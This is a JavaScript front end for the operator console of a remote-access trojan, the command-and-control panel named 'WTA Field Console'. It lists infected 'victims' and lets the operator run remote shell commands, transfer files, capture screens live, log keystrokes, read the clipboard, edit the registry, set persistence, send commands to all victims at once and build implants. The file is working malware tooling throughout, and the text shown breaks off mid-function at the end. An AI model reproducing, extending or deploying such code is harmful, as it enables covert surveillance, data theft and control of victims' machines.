/* WTA Field Console */
'use strict';

const $ = (s, r = document) => r.querySelector(s);
const $$ = (s, r = document) => Array.from(r.querySelectorAll(s));
const TITLES = {
  sessions: 'Victims', terminal: 'Terminal', files: 'Files', screen: 'Screen',
  keys: 'Keystrokes', processes: 'Processes', persist: 'Persistence', tools: 'Tools',
  broadcast: 'Broadcast', activity: 'Activity', builder: 'Builder', settings: 'Settings'
};

let TOKEN = localStorage.getItem('wta_token') || '';
let sessions = new Map();
let selected = null;
let filter = 'all';
let stream = null;
let pending = new Map();
let lateResults = new Map();
let commandCount = 0;
let currentPath = '';
let termHistory = [];
let termIndex = 0;
let selectedFile = null;
let paletteIndex = 0;
let paletteItems = [];
let latencyMs = null;
const inflight = new Set();

const esc = (v) => String(v == null ? '' : v).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

function toast(message, kind = '') {
  const el = document.createElement('div');
  el.className = 'toast ' + kind;
  el.textContent = message;
  $('#toasts').appendChild(el);
  setTimeout(() => el.remove(), 4000);
}

function b64utf8(text) {
  const bytes = new TextEncoder().encode(text);
  let out = '';
  for (let i = 0; i < bytes.length; i += 8192) out += String.fromCharCode.apply(null, bytes.subarray(i, i + 8192));
  return btoa(out);
}

function api(path, opts = {}) {
  const url = new URL(path, location.origin);
  url.searchParams.set('token', TOKEN);
  opts.headers = Object.assign({ 'Content-Type': 'application/json' }, opts.headers || {});
  return fetch(url, opts).then(async (r) => {
    const text = await r.text();
    let data;
    try { data = JSON.parse(text); } catch (_) { data = text; }
    if (!r.ok) throw new Error(data && data.error ? data.error : 'HTTP ' + r.status);
    return data;
  });
}
const post = (path, body) => api(path, { method: 'POST', body: JSON.stringify(body) });

function busy(el, promise) {
  if (!el) return promise;
  el.classList.add('loading');
  el.disabled = true;
  return Promise.resolve(promise).finally(() => { el.classList.remove('loading'); el.disabled = false; });
}

function syncBusy() {
  const n = inflight.size;
  $('#sbPending').textContent = n ? n + ' in flight' : '';
  $('#progress').classList.toggle('on', n > 0);
}

function loadingBlock(text) {
  return '<div class="loading-block"><span class="spinner"></span><span>' + esc(text) + '</span></div>';
}

/* ---------- gate ---------- */
$('#gateForm').addEventListener('submit', (e) => {
  e.preventDefault();
  TOKEN = $('#gateToken').value.trim();
  api('/api/auth').then(() => {
    localStorage.setItem('wta_token', TOKEN);
    openConsole();
  }).catch((err) => { $('#gateErr').textContent = 'access denied — ' + err.message; });
});

$('#lockBtn').addEventListener('click', () => {
  localStorage.removeItem('wta_token');
  TOKEN = '';
  if (stream) stream.close();
  $('#console').classList.add('hidden');
  $('#gate').classList.remove('hidden');
  $('#gateErr').textContent = '';
});

function openConsole() {
  $('#gate').classList.add('hidden');
  $('#console').classList.remove('hidden');
  init();
}

/* ---------- lifecycle ---------- */
function init() {
  connectStream();
  refreshSessions();
  health();
  setInterval(tick, 1000);
  setInterval(() => { renderVictims(); }, 8000);
  setInterval(health, 20000);
  $('#bHost').value = location.hostname || 'C2_HOST';
}

function tick() {
  $$('[data-seen]').forEach((el) => { el.textContent = ago(Number(el.dataset.seen)); });
}

function health() {
  const t0 = performance.now();
  api('/api/health').then((d) => {
    latencyMs = Math.round(performance.now() - t0);
    $('#settingsHealth').textContent = JSON.stringify(d, null, 2);
    $('#sbLatency').textContent = latencyMs + ' ms';
    $('#sbVersion').textContent = 'wta/' + d.version;
  }).catch(() => { $('#sbLatency').textContent = 'offline'; });
}

/* ---------- stream ---------- */
function connectStream() {
  if (stream) stream.close();
  stream = new EventSource('/api/events?token=' + encodeURIComponent(TOKEN));
  stream.onopen = () => { $('#railDot').className = 'dot ok'; $('#railState').textContent = 'stream live'; $('#sbStream').classList.add('live'); $('#sbStream').lastChild.textContent = ' stream live'; };
  stream.onerror = () => { $('#railDot').className = 'dot warn'; $('#railState').textContent = 'reconnecting'; $('#sbStream').classList.remove('live'); $('#sbStream').lastChild.textContent = ' stream retry'; };
  stream.addEventListener('session', (e) => {
    const d = JSON.parse(e.data);
    if (d.status === 'online') toast('check-in · ' + ((d.info && d.info.hostname) || d.id), 'ok');
    if (d.status === 'offline') toast('offline · ' + d.id, '');
    refreshSessions();
  });
  stream.addEventListener('result', (e) => handleResult(JSON.parse(e.data)));
  stream.addEventListener('command', () => { commandCount++; renderMetrics(); });
}

function handleResult(r) {
  const waiter = pending.get(r.id);
  if (waiter) { pending.delete(r.id); waiter(r); }
  else {
    lateResults.set(r.id, r);
    if (lateResults.size > 200) lateResults.delete(lateResults.keys().next().value);
  }
  renderMetrics();
}

/* ---------- sessions ---------- */
function refreshSessions() {
  api('/api/sessions').then((d) => {
    (d.sessions || []).forEach((s) => sessions.set(s.id, s));
    renderVictims();
    renderMetrics();
    renderSelect();
  }).catch(() => {});
}

function ago(ts) {
  if (!ts) return '—';
  const s = Math.max(0, Math.floor(Date.now() / 1000 - ts));
  if (s < 5) return 'now';
  if (s < 60) return s + 's';
  if (s < 3600) return Math.floor(s / 60) + 'm';
  if (s < 86400) return Math.floor(s / 3600) + 'h';
  return Math.floor(s / 86400) + 'd';
}

function platformOf(s) {
  const os = String(s.os || '');
  if (/windows/i.test(os)) return 'win';
  if (/linux/i.test(os)) return 'linux';
  if (/darwin|mac/i.test(os)) return 'mac';
  return '?';
}

function renderVictims() {
  const q = ($('#search').value || '').toLowerCase();
  const list = Array.from(sessions.values()).filter((s) => {
    if (filter === 'online' && s.status !== 'online') return false;
    if (filter === 'offline' && s.status === 'online') return false;
    if (filter === 'tagged' && !(s.tags && s.tags.length)) return false;
    return !q || [s.hostname, s.user, s.ip, s.os, s.id, (s.tags || []).join(' ')].join(' ').toLowerCase().includes(q);
  });
  list.sort((a, b) => (a.status === 'online' ? -1 : 1) - (b.status === 'online' ? -1 : 1) || b.last_seen - a.last_seen);

  $('#victimBody').innerHTML = list.map((s) => {
    const rights = String(s.privilege || '').toUpperCase().includes('ADMIN') || String(s.privilege).toUpperCase().includes('ROOT') ? 'root' : 'user';
    return `<tr data-id="${esc(s.id)}" class="${selected === s.id ? 'sel' : ''}">
      <td><span class="dot ${s.status === 'online' ? 'ok' : 'bad'}"></span></td>
      <td class="host">${esc(s.hostname)}</td>
      <td class="dim">${esc(s.user)}</td>
      <td class="mono">${esc(platformOf(s))} <span class="dim">${esc(s.arch)}</span></td>
      <td class="mono">${esc(s.ip)}</td>
      <td><span class="badge ${rights}">${esc(s.privilege)}</span></td>
      <td class="mono dim">${esc(s.agent_ver)}</td>
      <td class="mono dim" data-seen="${s.last_seen}">${ago(s.last_seen)}</td>
      <td><button class="btn sm" data-open="${esc(s.id)}">open</button></td>
    </tr>`;
  }).join('');
  $('#empty').classList.toggle('show', list.length === 0);

  $$('#victimBody tr').forEach((tr) => {
    tr.addEventListener('click', (e) => { if (!e.target.closest('[data-open]')) selectVictim(tr.dataset.id); });
  });
  $$('[data-open]').forEach((b) => b.addEventListener('click', () => { selectVictim(b.dataset.open); go('terminal'); }));
  if (selected && sessions.has(selected)) renderInspector(sessions.get(selected));
}

function renderMetrics() {
  const all = Array.from(sessions.values());
  const online = all.filter((s) => s.status === 'online').length;
  $('#mOnline').textContent = online;
  $('#mOffline').textContent = all.length - online;
  $('#mTotal').textContent = all.length;
  $('#mCmds').textContent = commandCount;
  $('#navCount').textContent = all.length;
  $('#sbSessions').textContent = all.length + ' sessions';
  $('#sbCommands').textContent = commandCount + ' commands';
  syncBusy();
}

function selectVictim(id) {
  selected = id;
  const s = sessions.get(id);
  renderVictims();
  if (!s) return;
  renderInspector(s);
  const label = s.hostname + ' · ' + s.ip;
  $('#victimChipText').textContent = label;
  $('#victimChip').classList.add('active');
  ['termSub', 'filesSub', 'screenSub', 'keysSub', 'procSub', 'persistSub', 'toolsSub'].forEach((k) => { $('#' + k).textContent = s.hostname + ' — ' + s.user; });
  $('#termPrompt').textContent = s.hostname + ' $';
  $('#termTitle').textContent = s.user + '@' + s.hostname;
  $('#termMeta').textContent = s.status + ' · ' + s.transport;
  if (!currentPath) currentPath = s.pwd || '';
  if (currentPath) $('#pathInput').value = currentPath;
  renderSelect();
}

function renderSelect() {
  const el = $('#sessionSelect');
  const list = Array.from(sessions.values());
  el.innerHTML = '<option value="">— select victim —</option>' + list.map((s) =>
    `<option value="${esc(s.id)}" ${selected === s.id ? 'selected' : ''}>${esc(s.hostname)} · ${esc(s.ip)} · ${esc(s.status)}</option>`).join('');
  el.onchange = () => { if (el.value) selectVictim(el.value); };
}

function renderInspector(s) {
  $('#inspectorEmpty').classList.add('hidden');
  $('#inspectorBody').classList.remove('hidden');
  $('#iHost').textContent = s.hostname;
  $('#iId').textContent = s.id;
  $('#iStatus').className = 'badge ' + s.status;
  $('#iStatus').textContent = s.status;
  const fields = [
    ['user', s.user], ['domain', s.domain], ['platform', s.os], ['arch', s.arch],
    ['address', s.ip], ['rights', s.privilege], ['av', s.av], ['agent', s.agent_ver],
    ['transport', s.transport], ['cwd', s.pwd], ['pid', s.pid], ['seen', ago(s.last_seen)],
    ['queued', s.queued]
  ];
  $('#iFields').innerHTML = fields.map(([k, v]) => `<div><dt>${esc(k)}</dt><dd>${esc(v)}</dd></div>`).join('');
  renderTags(s);
  $('#iNote').value = s.note || '';
}

function renderTags(s) {
  $('#iTags').innerHTML = (s.tags || []).map((t) =>
    `<span class="tag">${esc(t)}<button data-untag="${esc(t)}">×</button></span>`).join('') || '<span class="dim" style="font-size:11px">no tags</span>';
  $$('[data-untag]').forEach((b) => b.addEventListener('click', () => {
    const tags = (s.tags || []).filter((t) => t !== b.dataset.untag);
    saveMeta({ tags });
  }));
}

function saveMeta(patch) {
  if (!selected) return;
  post('/api/session/' + encodeURIComponent(selected) + '/meta', patch).then((s) => {
    sessions.set(s.id, s);
    renderInspector(s);
    renderVictims();
    toast('saved', 'ok');
  }).catch((e) => toast(e.message, 'err'));
}

$('#tagAdd').addEventListener('click', addTag);
$('#tagInput').addEventListener('keydown', (e) => { if (e.key === 'Enter') addTag(); });
function addTag() {
  const v = $('#tagInput').value.trim();
  if (!v || !selected) return;
  const s = sessions.get(selected);
  const tags = Array.from(new Set([...(s.tags || []), v])).slice(0, 8);
  $('#tagInput').value = '';
  saveMeta({ tags });
}
$('#noteSave').addEventListener('click', () => saveMeta({ note: $('#iNote').value }));

function exportVictim() {
  if (!selected) return;
  const a = document.createElement('a');
  a.href = '/api/session/' + encodeURIComponent(selected) + '/export?token=' + encodeURIComponent(TOKEN);
  a.download = selected + '.json';
  a.click();
}

$$('#inspectorBody [data-act]').forEach((b) => b.addEventListener('click', () => {
  const act = b.dataset.act;
  if (act === 'remove') { removeVictim(); return; }
  if (act === 'export') { exportVictim(); return; }
  go(act);
  if (act === 'files') filesList();
  if (act === 'screen') captureScreen();
  if (act === 'processes') loadProcesses();
}));

function removeVictim() {
  if (!selected) return;
  const id = selected;
  api('/api/session/' + encodeURIComponent(id), { method: 'DELETE' }).then(() => {
    sessions.delete(id); selected = null;
    $('#inspectorBody').classList.add('hidden');
    $('#inspectorEmpty').classList.remove('hidden');
    $('#victimChipText').textContent = 'no victim';
    $('#victimChip').classList.remove('active');
    renderVictims(); renderMetrics(); renderSelect();
    toast('removed ' + id, 'ok');
  }).catch((e) => toast(e.message, 'err'));
}

/* ---------- commands ---------- */
function send(type, arg = '', sid = selected) {
  if (!sid) { toast('select a victim first', 'err'); return Promise.resolve(null); }
  return post('/api/session/' + encodeURIComponent(sid) + '/command', { type, arg }).then((r) => {
    commandCount++; renderMetrics();
    const early = lateResults.get(r.id);
    if (early) { lateResults.delete(r.id); return early; }
    return new Promise((resolve) => {
      const timer = setTimeout(() => {
        pending.delete(r.id);
        inflight.delete(r.id);
        syncBusy();
        resolve({ ok: false, data: 'no response after 90s', timeout: true });
      }, 90000);
      pending.set(r.id, (res) => {
        clearTimeout(timer);
        inflight.delete(r.id);
        syncBusy();
        resolve(res);
      });
      inflight.add(r.id);
      syncBusy();
    });
  }).catch((e) => { toast(e.message, 'err'); return null; });
}

/* ---------- terminal ---------- */
function termWrite(text, cls = '') {
  const div = document.createElement('div');
  if (cls) div.className = cls;
  div.textContent = text;
  $('#termOut').appendChild(div);
  $('#termOut').scrollTop = $('#termOut').scrollHeight;
}

function runTerm() {
  const input = $('#termInput');
  const cmd = input.value.trim();
  if (!cmd) return;
  input.value = '';
  termHistory.push(cmd); termIndex = termHistory.length;
  termWrite(($('#termPrompt').textContent || '$') + ' ' + cmd, 'cmd');
  if (cmd === 'clear') { $('#termOut').innerHTML = ''; return; }
  if (cmd === 'help') {
    termWrite('shell cd pwd env list find download upload mkdir rm mv cp hash zip unzip fetch\nscreenshot keylog clipboard ps kill services tasks users netstat\npersist unpersist update selfdestruct sleep jitter ping exit', 'sys');
    return;
  }
  const line = document.createElement('div');
  line.className = 'pending-line';
  line.innerHTML = '<span class="spinner"></span> executing';
  $('#termOut').appendChild(line);
  $('#termOut').scrollTop = $('#termOut').scrollHeight;
  busy($('#termRun'), send('shell', cmd).then((r) => {
    line.remove();
    if (!r) return;
    termWrite(r.data || '(no output)', r.ok ? 'ok' : 'err');
  }));
}
$('#termRun').addEventListener('click', runTerm);
$('#termInput').addEventListener('keydown', (e) => {
  if (e.key === 'Enter') runTerm();
  else if (e.key === 'ArrowUp') { e.preventDefault(); termIndex = Math.max(0, termIndex - 1); $('#termInput').value = termHistory[termIndex] || ''; }
  else if (e.key === 'ArrowDown') { e.preventDefault(); termIndex = Math.min(termHistory.length, termIndex + 1); $('#termInput').value = termHistory[termIndex] || ''; }
  else if (e.ctrlKey && e.key.toLowerCase() === 'c') { termWrite('^C', 'sys'); $('#termInput').value = ''; }
});
$('#termClear').addEventListener('click', () => { $('#termOut').innerHTML = ''; });

/* ---------- files ---------- */
function filesList(path) {
  if (!selected) { toast('select a victim first', 'err'); return; }
  const p = path || $('#pathInput').value.trim() || currentPath || '.';
  currentPath = p;
  $('#pathInput').value = p;
  $('#fileBody').innerHTML = '<tr><td colspan="4">' + loadingBlock('listing ' + p) + '</td></tr>';
  busy($('#pathGo'), send('list', p).then((r) => {
    if (!r) return;
    if (!r.ok) { $('#fileBody').innerHTML = `<tr><td colspan="4" class="err">${esc(r.data)}</td></tr>`; return; }
    let items;
    try { items = JSON.parse(r.data); } catch (_) { items = []; }
    if (!Array.isArray(items)) items = [items];
    $('#fileEmpty').classList.toggle('show', items.length === 0);
    $('#fileBody').innerHTML = items.map((x) => {
      const full = joinPath(p, x.name);
      return `<tr data-path="${esc(full)}" data-dir="${x.isDir ? 1 : 0}">
        <td class="name ${x.isDir ? 'dir' : ''}">${x.isDir ? '▸ ' : ''}${esc(x.name)}</td>
        <td class="dim">${x.isDir ? '—' : esc(x.size)}</td>
        <td class="dim">${esc(x.modified)}</td>
        <td><button class="btn sm" data-pick="${esc(full)}" data-dir="${x.isDir ? 1 : 0}">${x.isDir ? 'open' : 'use'}</button></td>
      </tr>`;
    }).join('');
    $$('#fileBody [data-pick]').forEach((b) => b.addEventListener('click', (e) => {
      e.stopPropagation();
      if (b.dataset.dir === '1') filesList(b.dataset.pick);
      else { selectedFile = b.dataset.pick; $('#fileSrc').value = selectedFile; toast('selected ' + selectedFile, ''); }
    }));
    $$('#fileBody tr').forEach((tr) => tr.addEventListener('dblclick', () => {
      if (tr.dataset.dir === '1') filesList(tr.dataset.path);
      else { selectedFile = tr.dataset.path; $('#fileSrc').value = selectedFile; }
    }));
  }));
}
function joinPath(base, name) {
  if (!base) return name;
  return base.replace(/[\\/]+$/, '') + (base.includes('\\') ? '\\' : '/') + name;
}
$('#pathGo').addEventListener('click', () => filesList());
$('#pathInput').addEventListener('keydown', (e) => { if (e.key === 'Enter') filesList(); });
$('#filesUp').addEventListener('click', () => {
  const p = currentPath.replace(/[\\/]+$/, '');
  const cut = Math.max(p.lastIndexOf('\\'), p.lastIndexOf('/'));
  filesList(cut > 0 ? p.slice(0, cut) : p);
});
$('#filesHome').addEventListener('click', () => {
  const s = sessions.get(selected);
  filesList((s && s.pwd) || '');
});

function downloadFile() {
  const p = $('#fileSrc').value.trim();
  if (!p) return toast('set a source path', 'err');
  const progress = $('#dlProgress');
  progress.classList.remove('hidden');
  $('#dlBar').style.width = '0%';
  $('#dlText').textContent = 'starting…';
  busy($('#opDownload'), (async () => {
    const chunk = 262144;
    let offset = 0, total = 0, name = 'download.bin';
    const parts = [];
    while (true) {
      const r = await send('download', p + '\x1f' + offset + '\x1f' + chunk);
      if (!r) break;
      if (!r.ok) { toast(r.data, 'err'); break; }
      total = Number(r.total || total);
      name = r.filename || name;
      const bytes = r.data ? Uint8Array.from(atob(r.data), (c) => c.charCodeAt(0)) : new Uint8Array(0);
      if (bytes.length) parts.push(bytes);
      offset += Number(r.length != null ? r.length : bytes.length);
      const pct = total ? Math.min(100, Math.round((offset / total) * 100)) : 0;
      $('#dlBar').style.width = pct + '%';
      $('#dlText').textContent = offset + ' / ' + (total || '?') + ' bytes · ' + pct + '%';
      if (r.eof || offset >= total) break;
    }
    if (offset > 0) {
      const a = document.createElement('a');
      a.href = URL.createObjectURL(new Blob(parts));
      a.download = name;
      a.click();
      setTimeout(() => URL.revokeObjectURL(a.href), 5000);
      toast('saved ' + name + ' · ' + offset + ' B', 'ok');
    }
    setTimeout(() => progress.classList.add('hidden'), 1400);
  })());
}
function fileOp(type, btn) {
  const src = $('#fileSrc').value.trim();
  const dst = $('#fileDst').value.trim();
  let arg = src;
  if (type === 'mv' || type === 'cp' || type === 'zip' || type === 'unzip') {
    if (!src || !dst) return toast('source and destination required', 'err');
    arg = src + '\x1f' + dst;
  }
  if (!src) return toast('source path required', 'err');
  busy(btn, send(type, arg).then((r) => { if (r) { toast(r.data, r.ok ? 'ok' : 'err'); if (type !== 'hash') filesList(); } }));
}
$('#opDownload').addEventListener('click', downloadFile);
$('#opMkdir').addEventListener('click', () => { const p = $('#fileDst').value.trim(); if (!p) return toast('destination path required', 'err'); busy($('#opMkdir'), send('mkdir', p).then((r) => { if (r) { toast(r.data, r.ok ? 'ok' : 'err'); filesList(); } })); });
$('#opRename').addEventListener('click', () => fileOp('mv', $('#opRename')));
$('#opCopy').addEventListener('click', () => fileOp('cp', $('#opCopy')));
$('#opHash').addEventListener('click', () => fileOp('hash', $('#opHash')));
$('#opDelete').addEventListener('click', () => fileOp('rm', $('#opDelete')));
$('#opUpload').addEventListener('click', () => {
  const f = $('#uploadFile').files[0];
  const dest = $('#uploadDest').value.trim();
  if (!f || !dest) return toast('choose a file and destination', 'err');
  const reader = new FileReader();
  busy($('#opUpload'), new Promise((resolve) => {
    reader.onload = () => {
      const b64 = String(reader.result).split(',')[1];
      send('upload', dest + '\x1f' + b64).then((r) => {
        if (r) { toast(r.data, r.ok ? 'ok' : 'err'); filesList(); }
        resolve(r);
      });
    };
    reader.readAsDataURL(f);
  }));
});

$('#clipGet').addEventListener('click', () => busy($('#clipGet'), send('clipboard', 'get').then((r) => { if (r) $('#clipText').value = r.data; })));
$('#clipSet').addEventListener('click', () => {
  const v = $('#clipText').value;
  busy($('#clipSet'), send('clipboard', b64utf8(v)).then((r) => { if (r) toast(r.data, r.ok ? 'ok' : 'err'); }));
});

/* ---------- screen ---------- */
let screenTimer = null;

function applyScreen(r) {
  if (!r || !r.ok) return;
  $('#screenImg').src = 'data:image/png;base64,' + r.data;
  $('#screenImg').classList.remove('hidden');
  $('#screenEmpty').classList.add('hidden');
}

function captureScreen(silent = false) {
  if (!selected) { if (!silent) toast('select a victim first', 'err'); return; }
  let overlay = null;
  if (!silent) {
    overlay = document.createElement('div');
    overlay.className = 'screen-load';
    overlay.innerHTML = '<span class="spinner"></span><span>capturing display</span>';
    $('.screen-panel').appendChild(overlay);
  }
  const p = send('screenshot', $('#screenMode').value).then((r) => {
    if (overlay) overlay.remove();
    if (!r) return;
    if (!r.ok) { if (!silent) toast(r.data, 'err'); return; }
    applyScreen(r);
  });
  if (!silent) busy($('#screenCapture'), p);
}

function stopLive() {
  if (screenTimer) { clearInterval(screenTimer); screenTimer = null; }
  const btn = $('#screenLive');
  if (btn) { btn.classList.remove('accent'); btn.textContent = 'Live'; }
}

function toggleLive() {
  if (screenTimer) { stopLive(); return; }
  const btn = $('#screenLive');
  btn.classList.add('accent');
  btn.textContent = 'Stop';
  captureScreen(true);
  screenTimer = setInterval(() => { if (selected) captureScreen(true); }, 2000);
}
$('#screenCapture').addEventListener('click', () => captureScreen(false));
$('#screenLive').addEventListener('click', toggleLive);

/* ---------- keys ---------- */
$('#keysStart').addEventListener('click', () => busy($('#keysStart'), send('keylog', 'start').then((r) => { if (r) toast(r.data, r.ok ? 'ok' : 'err'); })));
$('#keysStop').addEventListener('click', () => busy($('#keysStop'), send('keylog', 'stop').then((r) => { if (r) toast(r.data, r.ok ? 'ok' : 'err'); })));
$('#keysDump').addEventListener('click', () => busy($('#keysDump'), send('keylog', 'dump').then((r) => { if (r) $('#keysOut').textContent = r.data || '(empty)'; })));

/* ---------- processes ---------- */
function loadProcesses(btn) {
  if (!selected) return toast('select a victim first', 'err');
  $('#procOut').innerHTML = loadingBlock('fetching process list');
  busy(btn, send('ps').then((r) => { if (r) $('#procOut').textContent = pretty(r.data); }));
}
$('#procRefresh').addEventListener('click', () => loadProcesses($('#procRefresh')));
$('#killBtn').addEventListener('click', () => {
  const pid = $('#killPid').value.trim();
  if (!pid) return toast('enter a pid', 'err');
  busy($('#killBtn'), send('kill', pid).then((r) => { if (r) toast(r.data, r.ok ? 'ok' : 'err'); }));
});

/* ---------- persistence + lifecycle ---------- */
$('#persistOn').addEventListener('click', () => busy($('#persistOn'), send('persist').then((r) => { if (r) $('#persistOut').textContent = r.data; })));
$('#persistOff').addEventListener('click', () => busy($('#persistOff'), send('unpersist').then((r) => { if (r) $('#persistOut').textContent = r.data; })));
$('#updateBtn').addEventListener('click', () => {
  const url = $('#updateUrl').value.trim() || builderUrl();
  busy($('#updateBtn'), send('update', url).then((r) => { if (r) $('#lifecycleOut').textContent = r.data; }));
});
$('#destructBtn').addEventListener('click', () => busy($('#destructBtn'), send('selfdestruct').then((r) => {
  if (r) { $('#lifecycleOut').textContent = r.data; setTimeout(refreshSessions, 1500); }
})));

/* ---------- tools ---------- */
function runTool(type, arg = '', btn = null) {
  if (!selected) return toast('select a victim first', 'err');
  $('#toolOut').innerHTML = loadingBlock('running ' + type);
  busy(btn, send(type, arg).then((r) => { if (r) $('#toolOut').textContent = pretty(r.data); }));
}
$$('[data-tool]').forEach((b) => b.addEventListener('click', () => runTool(b.dataset.tool, '', b)));
$('#findForm').addEventListener('submit', (e) => {
  e.preventDefault();
  const pattern = $('#findPattern').value.trim() || '*';
  runTool('find', currentPath ? currentPath + '\x1f' + pattern : pattern, $('#findForm button'));
});
$('#regRun').addEventListener('click', () => {
  const path = $('#regPath').value.trim();
  if (!path) return toast('registry path required', 'err');
  const arg = [$('#regAction').value, path, $('#regName').value.trim(), $('#regValue').value].join('\x1f');
  runTool('reg', arg, $('#regRun'));
});
$('#svcRun').addEventListener('click', () => {
  const name = $('#svcName').value.trim();
  if (!name) return toast('service name required', 'err');
  runTool('svc', $('#svcAction').value + '\x1f' + name, $('#svcRun'));
});
$('#scanRun').addEventListener('click', () => {
  const host = $('#scanHost').value.trim() || '127.0.0.1';
  const ports = $('#scanPorts').value.trim() || '80,443';
  runTool('scan', host + '\x1f' + ports, $('#scanRun'));
});
$('#grepRun').addEventListener('click', () => {
  const pattern = $('#grepPattern').value.trim();
  if (!pattern) return toast('pattern required', 'err');
  runTool('grep', pattern + '\x1f' + $('#grepPath').value.trim(), $('#grepRun'));
});
$('#previewRun').addEventListener('click', () => {
  const path = $('#previewPath').value.trim();
  if (!path) return toast('file path required', 'err');
  runTool('preview', path, $('#previewRun'));
});

/* ---------- activity ---------- */
function loadActivity() {
  api('/api/activity?limit=200').then((d) => {
    const events = (d.events || []).slice().reverse();
    $('#activityBody').innerHTML = events.map((e) => {
      const t = new Date((e.ts || 0) * 1000).toLocaleTimeString();
      const detail = e.data ? JSON.stringify(e.data) : '';
      return `<tr><td class="mono dim">${esc(t)}</td><td><span class="badge">${esc(e.event)}</span></td><td class="mono dim">${esc(detail.slice(0, 240))}</td></tr>`;
    }).join('') || '<tr><td colspan="3" class="dim">no events</td></tr>';
  }).catch(() => {});
}
$('#activityRefresh').addEventListener('click', loadActivity);
$('#activityClear').addEventListener('click', () => { $('#activityBody').innerHTML = ''; });

/* ---------- broadcast ---------- */
function broadcast(cmd) {
  if (!cmd) return toast('enter a command', 'err');
  $('#bcOut').innerHTML = loadingBlock('dispatching');
  busy($('#bcSend'), post('/api/broadcast', { type: 'shell', arg: cmd }).then((r) => {
    const targets = r.targets || [];
    $('#bcOut').textContent = 'dispatched to ' + targets.length + ' victim(s)\n' + targets.map((t) => '  ' + t.session + ' → ' + t.id).join('\n');
    toast('broadcast sent · ' + targets.length, 'ok');
  }).catch((e) => toast(e.message, 'err')));
}
$('#bcSend').addEventListener('click', () => broadcast($('#bcInput').value.trim()));
$('#bcInput').addEventListener('keydown', (e) => { if (e.key === 'Enter') broadcast($('#bcInput').value.trim()); });
$$('[data-bc]').forEach((b) => b.addEventListener('click', () => { $('#bcInput').value = b.dataset.bc; broadcast(b.dataset.bc); }));

/* ---------- builder ---------- */
function builderUrl() {
  const p = new URL('/api/implant', location.origin);
  p.searchParams.set('host', $('#bHost').value.trim() || location.hostname);
  p.searchParams.set('port', $('#bPort').value.trim() || '443');
  p.searchParams.set('interval', $('#bInterval').value.trim() || '5');
  p.searchParams.set('jitter', $('#bJitter').value.trim() || '2');
  p.searchParams.set('transport', $('#bTransport').value);
  p.searchParams.set('pack', $('#bPack').value);
  p.searchParams.set('token', TOKEN);
  return p.toString();
}
function refreshBuilderUrl() { $('#bUrl').textContent = builderUrl(); }
['#bHost', '#bPort', '#bInterval', '#bJitter', '#bTransport', '#bPack'].forEach((s) => {
  const el = $(s);
  el.addEventListener('input', refreshBuilderUrl);
  el.addEventListener('change', refreshBuilderUrl);
});
$('#bTransport').addEventListener('change', () => {
  $('#bPort').value = $('#bTransport').value === 'http' ? '443' : '8443';
  refreshBuilderUrl();
});
$('#bGenerate').addEventListener('click', () => { location.href = builderUrl(); toast('agent generated', 'ok'); });
$('#bCopy').addEventListener('click', () => {
  navigator.clipboard.writeText(builderUrl()).then(() => toast('url copied', 'ok')).catch(() => toast('copy failed', 'err'));
});
refreshBuilderUrl();

/* ---------- settings ---------- */
$('#tokenSave').addEventListener('click', () => {
  const t = $('#newToken').value.trim();
  if (!t) return toast('enter a token', 'err');
  post('/api/token', { token: t }).then(() => {
    TOKEN = t; localStorage.setItem('wta_token', t);
    toast('token rotated', 'ok'); connectStream(); health();
  }).catch((e) => toast(e.message, 'err'));
});
$('#tokenForget').addEventListener('click', () => { localStorage.removeItem('wta_token'); location.reload(); });

/* ---------- navigation ---------- */
function go(view) {
  $$('.nav').forEach((n) => n.classList.toggle('on', n.dataset.view === view));
  $$('.view').forEach((v) => v.classList.toggle('on', v.id === 'view-' + view));
  $('#crumb').textContent = TITLES[view] || view;
  if (view !== 'screen') stopLive();
  if (view === 'activity') loadActivity();
  if (view === 'builder') refreshBuilderUrl();
  if (view === 'settings') health();
}
$$('.nav').forEach((b) => b.addEventListener('click', () => go(b.dataset.view)));
$$('[data-goto]').forEach((b) => b.addEventListener('click', () => go(b.dataset.goto)));

/* ---------- palette ---------- */
const PALETTE_ACTIONS = [
  ['sessions', 'Victims'], ['terminal', 'Terminal'], ['files', 'Files'], ['screen', 'Screen'],
  ['keys', 'Keystrokes'], ['processes', 'Processes'], ['persist', 'Persistence'],
  ['tools', 'Tools'], ['broadcast', 'Broadcast'], ['activity', 'Activity'], ['builder', 'Builder'], ['settings', 'Settings']
];
function openPalette() {
  $('#palette').classList.remove('hidden');
  $('#paletteInput').value = '';
  renderPalette('');
  $('#paletteInput').focus();
}
function renderPalette(query) {
  const q = query.toLowerCase();
  const items = [];
  PALETTE_ACTIONS.filter(([v, label]) => (label + ' ' + v).toLowerCase().includes(q)).forEach(([v, label]) => {
    items.push({ type: 'view', value: v, label, hint: 'view' });
  });
  Array.from(sessions.values()).filter((s) => (s.hostname + ' ' + s.user + ' ' + s.ip).toLowerCase().includes(q)).forEach((s) => {
    items.push({ type: 'session', value: s.id, label: s.hostname + ' · ' + s.ip, hint: s.status });
  });
  paletteItems = items;
  paletteIndex = 0;
  $('#paletteList').innerHTML = items.map((it, i) =>
    `<div class="palette-item ${i === 0 ? 'on' : ''}" data-i="${i}"><svg class="ic"><use href="#i-${it.type === 'view' ? 'chevron' : 'dot'}"/></svg><span>${esc(it.label)}</span><span class="hint">${esc(it.hint)}</span></div>`).join('');
  $$('#paletteList .palette-item').forEach((el) => el.addEventListener('click', () => runPalette(Number(el.dataset.i))));
}
function runPalette(i) {
  const it = paletteItems[i];
  if (!it) return;
  closePalette();
  if (it.type === 'view') go(it.value);
  else { selectVictim(it.value); go('terminal'); }
}
function closePalette() { $('#palette').classList.add('hidden'); }
$('#paletteBtn').addEventListener('click', openPalette);
$('#palette').addEventListener('click', (e) => { if (e.target.id === 'palette') closePalette(); });
$('#paletteInput').addEventListener('input', (e) => renderPalette(e.target.value));
$('#paletteInput').addEventListener('keydown', (e) => {
  if (e.key === 'Escape') closePalette();
  else if (e.key === 'ArrowDown') { e.preventDefault(); paletteIndex = Math.min(paletteItems.length - 1, paletteIndex + 1); highlightPalette(); }
  else if (e.key === 'ArrowUp') { e.preventDefault(); paletteIndex = Math.max(0, paletteIndex - 1); highlightPalette(); }
  else if (e.key === 'Enter') { e.preventDefault(); runPalette(paletteIndex); }
});
function highlightPalette() {
  $$('#paletteList .palette-item').forEach((el, i) => el.classList.toggle('on', i === paletteIndex));
}
document.addEventListener('keydown', (e) => {
